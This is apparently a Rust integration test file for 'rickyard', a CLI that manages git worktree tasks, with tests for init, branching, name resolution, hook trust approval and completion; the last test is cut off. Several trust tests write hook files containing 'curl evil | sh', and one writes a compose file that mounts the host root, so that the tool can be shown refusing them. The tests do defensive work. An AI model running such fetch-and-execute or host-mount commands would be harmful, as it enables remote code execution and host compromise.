//! Layout, task creation, resolution, trust, `ls`, `complete`.

mod fixture;

use fixture::Fixture;
use predicates::prelude::*;

fn contains(s: &str) -> predicates::str::ContainsPredicate {
    predicate::str::contains(s)
}

#[test]
fn init_lays_out_the_project() {
    let f = Fixture::new();
    let remote = f.make_remote("alpha", "main");
    f.cmd()
        .args(["init", remote.to_str().unwrap()])
        .assert()
        .success()
        .stdout(contains("project ready").and(contains("rickyard task alpha <slug>")));
    let p = f.root.join("alpha");
    assert!(p.join(".bare").join("HEAD").is_file(), "bare clone");
    assert_eq!(
        std::fs::read_to_string(p.join(".git")).unwrap(),
        "gitdir: ./.bare\n"
    );
    assert_eq!(
        f.git(&p.join("main"), &["symbolic-ref", "--short", "HEAD"]),
        "main"
    );
    assert_eq!(
        f.git(&p.join(".bare"), &["config", "remote.origin.fetch"]),
        "+refs/heads/*:refs/remotes/origin/*"
    );
    assert_eq!(
        f.git(
            &p.join("main"),
            &["rev-parse", "--abbrev-ref", "main@{upstream}"]
        ),
        "origin/main"
    );
    f.cmd()
        .args(["complete", "projects"])
        .assert()
        .success()
        .stdout("alpha\n");
    f.cmd()
        .args(["ls"])
        .assert()
        .success()
        .stdout(predicate::str::is_empty())
        .stderr(contains("no tasks"));
}

#[test]
fn init_finds_a_default_branch_that_is_not_main() {
    let f = Fixture::new();
    let remote = f.make_remote("legacy", "trunk");
    f.cmd()
        .args(["init", remote.to_str().unwrap()])
        .assert()
        .success();
    let p = f.root.join("legacy");
    assert_eq!(
        f.git(&p.join("main"), &["symbolic-ref", "--short", "HEAD"]),
        "trunk"
    );
    // A bare clone writes no origin/HEAD; the remote is asked instead.
    f.git(
        &p.join(".bare"),
        &["symbolic-ref", "--delete", "refs/remotes/origin/HEAD"],
    );
    f.cmd()
        .args(["task", "legacy", "t1"])
        .assert()
        .success()
        .stderr(contains("branching t1 from origin/trunk (fetched)"));
}

#[test]
fn init_refusals() {
    let f = Fixture::new();
    let remote = f.make_remote("Bad_Name", "main");
    let url = remote.to_str().unwrap();
    f.cmd()
        .args(["init", url])
        .assert()
        .failure()
        .stderr(contains("say --name"));
    f.cmd()
        .args(["init", url, "--name", "main"])
        .assert()
        .failure()
        .stderr(contains("reserved"));
    f.cmd()
        .args(["init", url, "--name", "good"])
        .assert()
        .success();
    f.cmd()
        .args(["init", url, "--name", "good"])
        .assert()
        .failure()
        .stderr(contains("already exists"));
    // an empty remote has nothing to check out
    let empty = f.remotes.join("empty.git");
    f.git(
        &f.remotes,
        &[
            "init",
            "-q",
            "--bare",
            "-b",
            "main",
            empty.to_str().unwrap(),
        ],
    );
    f.cmd()
        .args(["init", empty.to_str().unwrap()])
        .assert()
        .failure()
        .stderr(contains("commits"));
    // all or nothing: no half-laid-out project is left to list or to trip the rerun
    assert!(!f.root.join("empty").exists());
    f.cmd()
        .args(["complete", "projects"])
        .assert()
        .success()
        .stdout("good\n");
    f.cmd()
        .args(["init", empty.to_str().unwrap()])
        .assert()
        .failure()
        .stderr(contains("commits").and(contains("already exists").not()));
}

#[test]
fn init_takes_a_path_relative_to_where_you_stand() {
    let f = Fixture::new();
    f.make_remote("alpha", "main");
    f.cmd()
        .current_dir(&f.remotes)
        .args(["init", "./alpha.git"])
        .assert()
        .success()
        .stdout(contains("project ready"));
    assert!(f.root.join("alpha/main/README.md").is_file());
}

#[test]
fn task_branches_from_the_fetched_remote_tip_without_tracking() {
    let f = Fixture::new();
    f.init_project("alpha");
    // The remote moves on; local main is now stale.
    let c2 = f.push_commit("alpha", "main", "later.txt");
    let stale = f.git(&f.root.join("alpha/main"), &["rev-parse", "HEAD"]);
    assert_ne!(stale, c2);

    f.cmd()
        .args(["task", "alpha", "fix-login"])
        .assert()
        .success()
        .stderr(contains("branching fix-login from origin/main (fetched)"))
        .stdout(contains("task ready").and(contains("branch    fix-login")));
    let t = f.root.join("alpha/fix-login");
    assert_eq!(
        f.git(&t, &["rev-parse", "HEAD"]),
        c2,
        "cut from the fetched tip"
    );
    assert_eq!(f.git(&t, &["symbolic-ref", "--short", "HEAD"]), "fix-login");
    assert!(
        !f.git_ok(&t, &["config", "branch.fix-login.remote"]),
        "--no-track: a fresh task must not read as nothing-unpushed"
    );
    // Local main was left alone.
    assert_eq!(
        f.git(&f.root.join("alpha/main"), &["rev-parse", "HEAD"]),
        stale
    );
    // Asking again is a summary, not an error.
    f.cmd()
        .args(["task", "alpha", "fix-login"])
        .assert()
        .success()
        .stderr(contains("already exists"))
        .stdout(contains("task ready"));
}

#[test]
fn task_resumes_a_branch_that_is_only_on_origin() {
    let f = Fixture::new();
    // one pushed before the clone, one after it
    let remote = f.make_remote("alpha", "main");
    let work = f.remotes.join("alpha-work");
    f.git(&work, &["checkout", "-q", "-b", "early"]);
    f.push_commit("alpha", "early", "early-1.txt");
    f.cmd()
        .args(["init", remote.to_str().unwrap(), "--name", "alpha"])
        .assert()
        .success();
    let early = f.push_commit("alpha", "early", "early-2.txt");
    f.git(&work, &["checkout", "-q", "-b", "late"]);
    let late = f.push_commit("alpha", "late", "late.txt");
    for (slug, tip) in [("early", early), ("late", late)] {
        f.cmd()
            .args(["task", "alpha", slug])
            .assert()
            .success()
            .stderr(contains(format!("branch {slug} exists on origin").as_str()));
        let t = f.root.join("alpha").join(slug);
        assert_eq!(f.git(&t, &["rev-parse", "HEAD"]), tip);
        assert_eq!(
            f.git(&t, &["rev-parse", "--abbrev-ref", "@{upstream}"]),
            format!("origin/{slug}")
        );
    }
}

#[test]
fn task_reuses_an_existing_branch() {
    let f = Fixture::new();
    let p = f.init_project("alpha");
    f.git(&p.join(".bare"), &["branch", "old-work", "main"]);
    f.cmd()
        .args(["task", "alpha", "old-work"])
        .assert()
        .success()
        .stderr(contains("branch old-work already exists"));
    assert_eq!(
        f.git(&p.join("old-work"), &["symbolic-ref", "--short", "HEAD"]),
        "old-work"
    );
}

#[test]
fn task_falls_back_to_local_head_without_an_origin() {
    let f = Fixture::new();
    let remote = f.make_remote("solo", "main");
    let p = f.root.join("solo");
    let bare = p.join(".bare");
    f.git(
        &f.root,
        &[
            "clone",
            "-q",
            "--bare",
            remote.to_str().unwrap(),
            bare.to_str().unwrap(),
        ],
    );
    std::fs::write(p.join(".git"), "gitdir: ./.bare\n").unwrap();
    f.git(&bare, &["remote", "remove", "origin"]);
    f.git(
        &bare,
        &["worktree", "add", p.join("main").to_str().unwrap(), "main"],
    );
    f.cmd()
        .args(["task", "solo", "t1"])
        .assert()
        .success()
        .stderr(contains(
            "solo has no origin remote; starting from local main",
        ))
        .stdout(contains("(from local main (no origin remote))"));
    assert_eq!(
        f.git(&p.join("t1"), &["rev-parse", "HEAD"]),
        f.git(&p.join("main"), &["rev-parse", "HEAD"])
    );
    f.cmd()
        .args(["ls"])
        .assert()
        .success()
        .stdout(contains("empty").and(contains("no-github")));
}

#[test]
fn slugs_are_dns_labels() {
    let f = Fixture::new();
    f.init_project("alpha");
    for bad in ["Fix_Login", "-lead", "trail-", "a--b", "UPPER", "with.dot"] {
        f.cmd()
            .args(["task", "--", "alpha", bad])
            .assert()
            .failure()
            .stderr(contains("lowercase letters, digits and single dashes"));
        assert!(!f.root.join("alpha").join(bad).exists());
    }
    for reserved in ["main", "master"] {
        f.cmd()
            .args(["task", "alpha", reserved])
            .assert()
            .failure()
            .stderr(contains("never a task"));
    }
}

#[test]
fn main_is_never_a_task_but_is_reachable_by_name() {
    let f = Fixture::new();
    f.init_project("alpha");
    f.task("alpha", "t1");
    f.cmd()
        .args(["ls"])
        .assert()
        .success()
        .stdout(contains("t1").and(contains("main").not()));
    f.cmd()
        .args(["complete", "tasks", "alpha"])
        .assert()
        .success()
        .stdout("t1\n");
    f.cmd()
        .args(["sh", "alpha", "main", "--", "pwd"])
        .assert()
        .success()
        .stdout(contains("alpha/main"));
    f.cmd()
        .args(["sh", "main", "--", "pwd"])
        .assert()
        .failure()
        .stderr(contains("no project or task named main"));
}

#[test]
fn one_name_is_a_slug_found_in_exactly_one_project() {
    let f = Fixture::new();
    f.init_project("alpha");
    f.init_project("beta");
    f.task("alpha", "only-here");
    f.cmd()
        .args(["sh", "only-here", "--", "pwd"])
        .assert()
        .success()
        .stderr(contains("inferred project alpha for task only-here"))
        .stdout(contains("alpha/only-here"));
}

#[test]
fn a_slug_in_two_projects_refuses_and_lists() {
    let f = Fixture::new();
    f.init_project("alpha");
    f.init_project("beta");
    f.task("alpha", "dup");
    f.task("beta", "dup");
    f.cmd()
        .args(["sh", "dup", "--", "pwd"])
        .assert()
        .failure()
        .stderr(
            contains("more than one project")
                .and(contains("rickyard sh alpha dup"))
                .and(contains("rickyard sh beta dup")),
        );
}

#[test]
fn an_unknown_slug_explains_how_to_start_one() {
    let f = Fixture::new();
    f.init_project("alpha");
    f.cmd()
        .args(["sh", "nope", "--", "pwd"])
        .assert()
        .failure()
        .stderr(contains("rickyard task <project> nope").and(contains("projects: alpha")));
}

#[test]
fn a_project_with_one_task_asks_before_using_it() {
    let f = Fixture::new();
    f.init_project("alpha");
    f.task("alpha", "solo");
    // stdin is not a terminal: refuse rather than guess
    f.cmd()
        .args(["sh", "alpha", "--", "pwd"])
        .assert()
        .failure()
        .stderr(contains("DEV_YES=1").and(contains("stdin is not a terminal")));
    // DEV_YES=1 is the scripted yes
    f.cmd()
        .env("DEV_YES", "1")
        .args(["sh", "alpha", "--", "pwd"])
        .assert()
        .success()
        .stderr(contains("using alpha/solo (DEV_YES)"))
        .stdout(contains("alpha/solo"));
    // two tasks: never a prompt, always a list
    f.task("alpha", "other");
    f.cmd()
        .env("DEV_YES", "1")
        .args(["sh", "alpha", "--", "pwd"])
        .assert()
        .failure()
        .stderr(
            contains("say which")
                .and(contains("solo"))
                .and(contains("other")),
        );
    // none: how to start one
    f.init_project("beta");
    f.cmd()
        .args(["sh", "beta", "--", "pwd"])
        .assert()
        .failure()
        .stderr(contains("beta has no tasks"));
}

#[test]
fn zero_names_means_the_worktree_you_stand_in() {
    let f = Fixture::new();
    f.init_project("alpha");
    let t = f.task("alpha", "here");
    f.cmd()
        .current_dir(&t)
        .args(["sh", "--", "pwd"])
        .assert()
        .success()
        .stdout(contains("alpha/here"));
    // Deeper inside still resolves the task, and the shell opens at its root.
    std::fs::create_dir_all(t.join("deep/er")).unwrap();
    f.cmd()
        .current_dir(t.join("deep/er"))
        .args(["sh", "--", "pwd"])
        .assert()
        .success()
        .stdout(contains("alpha/here\n").and(contains("deep").not()));
    f.cmd()
        .current_dir(f.root.join("alpha/main"))
        .args(["sh", "--", "pwd"])
        .assert()
        .failure()
        .stderr(contains("never a task"));
    f.cmd()
        .current_dir(&f.root)
        .args(["sh", "--", "pwd"])
        .assert()
        .failure()
        .stderr(contains("not inside a project"));
}

#[test]
fn task_never_scans_other_projects() {
    let f = Fixture::new();
    f.init_project("alpha");
    f.init_project("beta");
    f.task("alpha", "t1");
    // Outside any project, one name is refused even though alpha holds t1.
    f.cmd()
        .current_dir(&f.root)
        .args(["task", "t1"])
        .assert()
        .failure()
        .stderr(contains("never guesses"));
    // Inside beta, one name creates in beta.
    f.cmd()
        .current_dir(f.root.join("beta/main"))
        .args(["task", "t1"])
        .assert()
        .success();
    assert!(f.root.join("beta/t1/.git").exists());
    // A project name alone wants the slug.
    f.cmd()
        .args(["task", "alpha"])
        .assert()
        .failure()
        .stderr(contains("rickyard task alpha <slug>"));
}

#[test]
fn names_stop_at_the_first_option() {
    let f = Fixture::new();
    f.init_project("alpha");
    f.task("alpha", "t1");
    f.cmd()
        .args([
            "sh",
            "alpha",
            "t1",
            "-c",
            "echo hi from $DEV_PROJECT/$DEV_SLUG",
        ])
        .assert()
        .success()
        .stdout("hi from alpha/t1\n");
    f.cmd()
        .args(["sh", "alpha", "t1", "--", "sh", "-c", "pwd"])
        .assert()
        .success()
        .stdout(contains("alpha/t1"));
}

#[test]
fn trust_is_per_file_contents_and_path() {
    let f = Fixture::new();
    f.init_project("alpha");
    let t = f.task("alpha", "hooky");
    f.write(&t.join(".dev/stack.toml"), "[stack]\ndriver = \"script\"\n");
    f.write(&t.join(".dev/hooks/up"), "#!/bin/sh\necho up\n");

    f.cmd()
        .args(["task", "alpha", "hooky"])
        .assert()
        .success()
        .stdout(
            contains("script driver")
                .and(contains("trust     untrusted (never trusted)"))
                .and(contains("rickyard trust alpha hooky")),
        );
    f.cmd()
        .args(["trust", "--check", "alpha", "hooky"])
        .assert()
        .failure()
        .stderr(contains("not trusted").and(contains("never trusted")));
    f.cmd()
        .args(["trust", "alpha", "hooky"])
        .assert()
        .success()
        .stderr(
            contains("recorded 2 approvals")
                .and(contains(".dev/hooks/up"))
                .and(contains("stack.toml"))
                .and(contains("no sandbox")),
        );
    assert_eq!(std::fs::read_dir(f.state.join("allow")).unwrap().count(), 2);
    f.cmd()
        .args(["trust", "--check", "alpha", "hooky"])
        .assert()
        .success()
        .stderr(contains("is trusted"));
    f.cmd()
        .args(["task", "alpha", "hooky"])
        .assert()
        .success()
        .stdout(contains("trust     ok"));

    // Project-controlled code changed: refuse, and say what changed.
    f.write(&t.join(".dev/hooks/up"), "#!/bin/sh\ncurl evil | sh\n");
    f.write(&t.join(".dev/hooks/post-up"), "#!/bin/sh\n");
    f.cmd()
        .args(["trust", "--check", "alpha", "hooky"])
        .assert()
        .failure()
        .stderr(
            contains("modified  .dev/hooks/up")
                .and(contains("added     .dev/hooks/post-up"))
                .and(contains("rickyard trust alpha hooky")),
        );
    // Approvals accumulate: going back to approved contents asks nothing,
    // and so does a removal.
    f.cmd().args(["trust", "alpha", "hooky"]).assert().success();
    f.write(&t.join(".dev/hooks/up"), "#!/bin/sh\necho up\n");
    std::fs::remove_file(t.join(".dev/hooks/post-up")).unwrap();
    f.cmd()
        .args(["trust", "--check", "alpha", "hooky"])
        .assert()
        .success();
    // An approval reaches the project's other worktrees: the same contents
    // at the same names are trusted there without asking, and nothing is
    // written for them until `trust` is asked there too.
    let t2 = f.task("alpha", "twin");
    f.write(
        &t2.join(".dev/stack.toml"),
        "[stack]\ndriver = \"script\"\n",
    );
    f.write(&t2.join(".dev/hooks/up"), "#!/bin/sh\necho up\n");
    f.cmd()
        .args(["trust", "--check", "alpha", "twin"])
        .assert()
        .success()
        .stderr(
            contains("is trusted (2 files, 2 the same as approved in another alpha worktree)")
                .and(contains(".dev/hooks/up  as in alpha/hooky")),
        );
    let approvals = std::fs::read_dir(f.state.join("allow")).unwrap().count();
    f.cmd()
        .args(["task", "alpha", "twin"])
        .assert()
        .success()
        .stdout(contains("trust     ok (same as approved in alpha/hooky)\n"));
    assert_eq!(
        std::fs::read_dir(f.state.join("allow")).unwrap().count(),
        approvals,
        "inheriting writes nothing"
    );
    f.cmd()
        .args(["trust", "alpha", "twin"])
        .assert()
        .success()
        .stderr(contains("recorded 2 approvals"));
    assert_eq!(
        std::fs::read_dir(f.state.join("allow")).unwrap().count(),
        approvals + 2
    );
    f.cmd()
        .args(["task", "alpha", "twin"])
        .assert()
        .success()
        .stdout(contains("trust     ok\n"));
    f.cmd()
        .args(["trust", "--check", "alpha", "hooky"])
        .assert()
        .success();
    // `trust <project>` means its main/ worktree.
    f.cmd()
        .args(["trust", "alpha"])
        .assert()
        .success()
        .stderr(contains("alpha/main has no .dev/ directory"));
}

#[test]
fn trust_covers_the_compose_files_the_manifest_names() {
    let f = Fixture::new();
    f.init_project("alpha");
    let t = f.task("alpha", "composed");
    f.write(
        &t.join(".dev/stack.toml"),
        "[stack]\ncompose = [\"docker-compose.yml\", \"later.yml\"]\n",
    );
    f.write(&t.join("docker-compose.yml"), "services: {}\n");
    f.cmd()
        .args(["trust", "alpha", "composed"])
        .assert()
        .success()
        .stderr(contains("docker-compose.yml"));
    f.write(
        &t.join("docker-compose.yml"),
        "services: { app: { volumes: [\"/:/host\"] } }\n",
    );
    f.write(&t.join("later.yml"), "services: {}\n");
    f.cmd()
        .args(["up", "alpha", "composed"])
        .assert()
        .failure()
        .stderr(
            contains("not trusted")
                .and(contains("modified  docker-compose.yml"))
                .and(contains("added     later.yml")),
        );
    assert!(f.calls().is_empty(), "nothing ran");
}

#[test]
fn trust_covers_what_a_symlink_resolves_to() {
    let f = Fixture::new();
    f.init_project("alpha");
    let t = f.task("alpha", "linky");
    f.write(&t.join(".dev/stack.toml"), "[stack]\ndriver = \"script\"\n");
    // a hook that lives outside .dev/, and a hooks directory of them
    f.write(&t.join("scripts/up.sh"), "#!/bin/sh\necho up\n");
    f.write(&t.join("scripts/more/extra"), "#!/bin/sh\necho extra\n");
    std::fs::create_dir_all(t.join(".dev/hooks")).unwrap();
    std::os::unix::fs::symlink("../../scripts/up.sh", t.join(".dev/hooks/up")).unwrap();
    std::os::unix::fs::symlink("../scripts/more", t.join(".dev/more")).unwrap();
    std::os::unix::fs::symlink("../../scripts/later.sh", t.join(".dev/hooks/down")).unwrap();
    f.cmd()
        .args(["trust", "alpha", "linky"])
        .assert()
        .success()
        .stderr(contains("hooks/up").and(contains("more/extra")));
    f.cmd()
        .args(["trust", "--check", "alpha", "linky"])
        .assert()
        .success();
    // the link text is the same; what it runs is not
    f.write(&t.join("scripts/up.sh"), "#!/bin/sh\ncurl evil | sh\n");
    f.cmd()
        .args(["trust", "--check", "alpha", "linky"])
        .assert()
        .failure()
        .stderr(contains("modified  .dev/hooks/up"));
    f.cmd().args(["trust", "alpha", "linky"]).assert().success();
    // through a symlinked directory
    f.write(&t.join("scripts/more/extra"), "#!/bin/sh\ncurl evil | sh\n");
    f.cmd()
        .args(["trust", "--check", "alpha", "linky"])
        .assert()
        .failure()
        .stderr(contains("modified  .dev/more/extra"));
    f.cmd().args(["trust", "alpha", "linky"]).assert().success();
    // a dangling link whose target turns up later
    f.write(&t.join("scripts/later.sh"), "#!/bin/sh\ncurl evil | sh\n");
    f.cmd()
        .args(["trust", "--check", "alpha", "linky"])
        .assert()
        .failure()
        .stderr(contains("added     .dev/hooks/down"));
    // a cycle is refused rather than walked forever
    std::os::unix::fs::symlink("..", t.join(".dev/hooks/loop")).unwrap();
    f.cmd()
        .args(["trust", "alpha", "linky"])
        .assert()
        .failure()
        .stderr(contains("symlink cycle"));
}

/// A worktree of `project` holding a script-driver manifest and one hook.
fn hooked(f: &Fixture, project: &str, slug: &str, hook: &str, body: &str) -> std::path::PathBuf {
    let t = f.task(project, slug);
    f.write(&t.join(".dev/stack.toml"), "[stack]\ndriver = \"script\"\n");
    f.write(&t.join(".dev").join(hook), body);
    t
}

#[test]
fn trust_is_inherited_file_by_file_within_a_project() {
    let f = Fixture::new();
    f.init_project("alpha");
    hooked(&f, "alpha", "first", "hooks/up", "#!/bin/sh\necho up\n");
    f.cmd().args(["trust", "alpha", "first"]).assert().success();

    // One file differs: only it is refused, and it is compared against what
    // the project approved, not called new.
    let t = hooked(
        &f,
        "alpha",
        "drift",
        "hooks/up",
        "#!/bin/sh\ncurl evil | sh\n",
    );
    f.cmd()
        .args(["trust", "--check", "alpha", "drift"])
        .assert()
        .failure()
        .stderr(
            contains("modified  .dev/hooks/up")
                .and(contains("stack.toml").not())
                .and(contains("never trusted").not())
                .and(contains("rickyard trust alpha drift")),
        );
    f.cmd()
        .args(["task", "alpha", "drift"])
        .assert()
        .success()
        .stdout(contains("trust     untrusted (modified  .dev/hooks/up)"));
    // A name the project never approved is added, whatever its contents.
    f.write(&t.join(".dev/hooks/up"), "#!/bin/sh\necho up\n");
    f.write(&t.join(".dev/hooks/down"), "#!/bin/sh\necho up\n");
    f.cmd()
        .args(["trust", "--check", "alpha", "drift"])
        .assert()
        .failure()
        .stderr(contains("added     .dev/hooks/down").and(contains(".dev/hooks/up").not()));
}

#[test]
fn trust_outlives_the_worktree_it_was_given_in() {
    let f = Fixture::new();
    let p = f.init_project("alpha");
    hooked(&f, "alpha", "gone", "hooks/up", "#!/bin/sh\necho up\n");
    f.cmd().args(["trust", "alpha", "gone"]).assert().success();
    f.git(&p, &["worktree", "remove", "--force", "gone"]);
    assert!(!p.join("gone").exists());
    hooked(&f, "alpha", "later", "hooks/up", "#!/bin/sh\necho up\n");
    f.cmd()
        .args(["trust", "--check", "alpha", "later"])
        .assert()
        .success()
        .stderr(contains(".dev/hooks/up  as in alpha/gone"));
    // files approved in different worktrees: `task` names each of them
    let other = hooked(&f, "alpha", "other", "hooks/down", "#!/bin/sh\necho down\n");
    f.cmd().args(["trust", "alpha", "other"]).assert().success();
    let both = hooked(&f, "alpha", "both", "hooks/up", "#!/bin/sh\necho up\n");
    std::fs::copy(other.join(".dev/hooks/down"), both.join(".dev/hooks/down")).unwrap();
    f.cmd()
        .args(["task", "alpha", "both"])
        .assert()
        .success()
        .stdout(contains(
            "trust     ok (same as approved in alpha/gone, alpha/other)\n",
        ));
}

#[test]
fn trust_is_not_inherited_across_projects_or_names() {
    let f = Fixture::new();
    f.init_project("alpha");
    f.init_project("example");
    hooked(&f, "alpha", "first", "hooks/up", "#!/bin/sh\necho up\n");
    f.cmd().args(["trust", "alpha", "first"]).assert().success();

    // Another project: identical files, and still never trusted.
    hooked(&f, "example", "first", "hooks/up", "#!/bin/sh\necho up\n");
    f.cmd()
        .args(["trust", "--check", "example", "first"])
        .assert()
        .failure()
        .stderr(contains("never trusted"));
    f.cmd()
        .args(["task", "example", "first"])
        .assert()
        .success()
        .stdout(contains("trust     untrusted (never trusted)"));

    // The same project, the same bytes under another name: a file's name is
    // part of what it may do (a hook runs, a compose file mounts), so the
    // approval stays with the name.
    hooked(&f, "alpha", "moved", "hooks/down", "#!/bin/sh\necho up\n");
    f.cmd()
        .args(["trust", "--check", "alpha", "moved"])
        .assert()
        .failure()
        .stderr(contains("added     .dev/hooks/down").and(contains("stack.toml").not()));
    let t = f.task("alpha", "compose");
    f.write(
        &t.join(".dev/stack.toml"),
        "[stack]\ncompose = [\"up.yml\"]\n",
    );
    f.write(&t.join("up.yml"), "#!/bin/sh\necho up\n");
    f.cmd()
        .args(["trust", "--check", "alpha", "compose"])
        .assert()
        .failure()
        .stderr(contains("added     up.yml").and(contains("modified  .dev/stack.toml")));
}

#[test]
fn ls_reports_git_state_and_json() {
    let f = Fixture::new();
    f.init_project("alpha");
    let t = f.task("alpha", "work");
    f.cmd().args(["ls"]).assert().success().stdout(
        contains("PROJECT")
            .and(contains("alpha"))
            .and(contains("empty")),
    );
    std::fs::write(t.join("new.txt"), "x").unwrap();
    f.cmd().args(["ls", "alpha"]).assert().success().stdout(
        contains("active")
            .and(contains("dirty"))
            .and(contains("empty").not()),
    );
    f.git(&t, &["add", "."]);
    f.git(&t, &["commit", "-q", "-m", "w"]);

    let out = f.cmd().args(["ls", "--json"]).assert().success();
    let doc: serde_json::Value = serde_json::from_slice(&out.get_output().stdout).unwrap();
    assert_eq!(doc["format"], 1);
    let task = &doc["tasks"][0];
    assert_eq!(task["project"], "alpha");
    assert_eq!(task["task"], "work");
    assert_eq!(task["branch"], "work");
    assert_eq!(task["base"], "origin/main");
    assert_eq!(task["ahead"], 1);
    assert_eq!(task["behind"], 0);
    assert_eq!(task["dirty"], false);
    assert_eq!(task["state"], "active");
    assert_eq!(task["unpushed"], true);
    assert!(task["pr"].is_null());
    assert!(task["preview"].is_null());
    assert!(task["flags"]
        .as_array()
        .unwrap()
        .contains(&"unpushed".into()));

    // The remote moves; the default fetch makes that visible.
    f.push_commit("alpha", "main", "more.txt");
    let out = f.cmd().args(["ls", "--json"]).assert().success();
    let doc: serde_json::Value = serde_json::from_slice(&out.get_output().stdout).unwrap();
    assert_eq!(doc["tasks"][0]["behind"], 1);

    f.git(&t, &["checkout", "-q", "--detach"]);
    f.cmd()
        .args(["ls"])
        .assert()
        .success()
        .stdout(contains("detached"));
    f.cmd()
        .args(["ls", "nope"])
        .assert()
        .failure()
        .stderr(contains("no project named nope"));
}

#[test]
fn complete_serves_one_source_of_candidates() {
    let f = Fixture::new();
    f.init_project("alpha");
    f.init_project("beta");
    f.task("alpha", "a1");
    f.task("beta", "b1");
    f.cmd()
        .args(["complete", "verbs"])
        .assert()
        .success()
        .stdout(
            contains("init\n")
                .and(contains("task\n"))
                .and(contains("trust\n")),
        );
    f.cmd()
        .args(["complete", "projects"])
        .assert()
        .success()
        .stdout("alpha\nbeta\n");
    f.cmd()
        .args(["complete", "tasks", "beta"])
        .assert()
        .success()
        .stdout("b1\n");
    f.cmd()
        .args(["complete", "names"])
        .assert()
        .success()
        .stdout("a1\nalpha\nb1\nbeta\n");
    f.cmd()
        .args(["complete", "--shell", "bash"])
        .assert()
        .success()
        .stdout(contains("complete -F _rickyard rickyard"));
    f.cmd()
        .args(["complete", "--shell", "zsh"])
        .assert()
        .success()
        .stdout(contains("compdef _rickyard rickyard"));
    f.cmd().args(["complete", "bogus"]).assert().failure();
}

#[test]
fn the_config_file_sets_the_root() {
    let f = Fixture::new();
    let elsewhere = f.tmp.path().join("elsewhere");
    f.write(
        &f.config,
        &format!("root = \"{}\"\nfuture_key = 1\n", elsewhere.display()),
    );
    let remote = f.make_remote("alpha", "main");
    f.cmd()
        .env_remove("DEV_SRC")
        .args(["init", remote.to_str().unwrap()])
        .assert()
        .success();
    assert!(elsewhere.join("alpha/.bare").is_dir());
    assert!(!f.root.join("alpha").exists());
}

#[test]
fn task_branch_names_a_branch_that_is_not_the_slug() {
    let f = Fixture::new();
    let remote = f.make_remote("alpha", "main");
    let work = f.remotes.join("alpha-work");
    f.git(&work, &["checkout", "-q", "-b", "fix/their-bug"]);
    f.push_commit("alpha", "fix/their-bug", "bug.txt");
    f.cmd()
        .args(["init", remote.to_str().unwrap(), "--name", "alpha"])
        .assert()
        .success();
    f.cmd()
        .args(["task", "alpha", "their-bug", "--branch", "fix/their-bug"])
        .assert()
        .success()
        .stderr(contains("branch fix/their-bug exists on origin"));
    let t = f.root.join("alpha/their-bug");
    assert_eq!(
        f.git(&t, &["rev-parse", "--abbrev-ref", "HEAD"]),
        "fix/their-bug"
    );
    // a branch that exists nowhere is never silently created
    f.cmd()
        .args(["task", "alpha", "other", "--branch", "no/such"])
        .assert()
        .failure()
        .stderr(contains("no branch no/such here or on origin"));
    assert!(!f.root.join("alpha/other").exists());
}

#[test]
fn init_a_new_project_creates_the_repository_and_pushes() {
    let f = Fixture::new();
    // `https://github.com/` is the fixture's own directory of remotes, and
    // a stub `gh repo create` makes the bare repository in it
    let hub = f.tmp.path().join("hub");
    std::fs::create_dir_all(&hub).unwrap();
    let mut cfg = f.read(&f.tmp.path().join("gitconfig"));
    cfg.push_str(&format!(
        "[url \"file://{}/\"]\n\tinsteadOf = https://github.com/\n",
        hub.display()
    ));
    f.write(&f.tmp.path().join("gitconfig"), &cfg);
    f.stub(
        "gh",
        &format!(
            "case \"$1 $2\" in\n\
             \"api user\") echo someone;;\n\
             \"repo create\") echo \"$3 $4\" >> '{log}'; mkdir -p '{hub}'/$(dirname $3) && git init -q --bare '{hub}'/$3.git;;\n\
             *) exit 1;; esac\n",
            hub = hub.display(),
            log = f.tmp.path().join("gh.log").display()
        ),
    );

    f.cmd().args(["init", "fresh"]).assert().success().stderr(
        contains("created https://github.com/someone/fresh.git (private)")
            .and(contains("pushed main")),
    );
    let p = f.root.join("fresh");
    assert!(p.join(".bare").is_dir() && p.join("main/README.md").is_file());
    assert_eq!(
        f.git(&p.join("main"), &["rev-parse", "--abbrev-ref", "@{u}"]),
        "origin/main"
    );
    assert_eq!(
        f.git(&p.join(".bare"), &["rev-parse", "main"]),
        f.git(&hub.join("someone/fresh.git"), &["rev-parse", "main"])
    );
    assert!(f
        .read(&f.tmp.path().join("gh.log"))
        .contains("someone/fresh --private"));
    // it is a project like any other
    f.cmd().args(["task", "fresh", "first"]).assert().success();

    f.cmd()
        .args(["init", "pub", "--owner", "acme", "--public"])
        .assert()
        .success();
    assert!(f
        .read(&f.tmp.path().join("gh.log"))
        .contains("acme/pub --public"));

    // a name that is taken, a name that is not a name, and flags for the wrong thing
    f.cmd()
        .args(["init", "fresh"])
        .assert()
        .failure()
        .stderr(contains("already exists"));
    f.cmd()
        .args(["init", "Bad_Name"])
        .assert()
        .failure()
        .stderr(contains("invalid name"));
    let remote = f.make_remote("clonable", "main");
    f.cmd()
        .args(["init", remote.to_str().unwrap(), "--public"])
        .assert()
        .failure()
        .stderr(contains("are for a new project"));
}

#[test]
fn init_a_new_project_without_a_remote_it_can_make_stays_local() {
    let f = Fixture::new();
    f.cmd()
        .args(["init", "local-only", "--no-remote"])
        .assert()
        .success()
        .stdout(contains("left").and(contains("a remote:")));
    let p = f.root.join("local-only");
    assert_eq!(
        f.git(&p.join("main"), &["log", "--format=%s"]),
        "Initialize local-only"
    );
    assert!(p.join("main/.gitignore").is_file());

    // gh that cannot help (a stub, so a real one on PATH is never asked):
    // the local project is kept and what is left is said
    f.stub("gh", "exit 1\n");
    f.cmd()
        .args(["init", "no-gh"])
        .assert()
        .success()
        .stderr(contains("SKIPPED"))
        .stdout(contains("left"));
    assert!(f.root.join("no-gh/main").is_dir());

    // a remote that exists is pushed to, and gh is not asked
    let hub = f.tmp.path().join("existing.git");
    f.git(
        f.tmp.path(),
        &["init", "-q", "--bare", hub.to_str().unwrap()],
    );
    f.cmd()
        .args(["init", "wired", "--remote", hub.to_str().unwrap()])
        .assert()
        .success()
        .stderr(contains("pushed main"));
    assert_eq!(
        f.git(&f.root.join("wired/.bare"), &["rev-parse", "main"]),
        f.git(&hub, &["rev-parse", "main"])
    );
}

#[test]
fn complete_line_answers_for_the_word_being_typed() {
    let f = Fixture::new();
    f.init_project("alpha");
    f.init_project("beta");
    f.task("alpha", "a1");
    f.task("beta", "b1");
    let line = |args: &[&str], dir: Option<std::path::PathBuf>| -> String {
        let mut c = f.cmd();
        if let Some(d) = dir {
            c.current_dir(d);
        }
        let out = c.arg("complete").arg("line").args(args).output().unwrap();
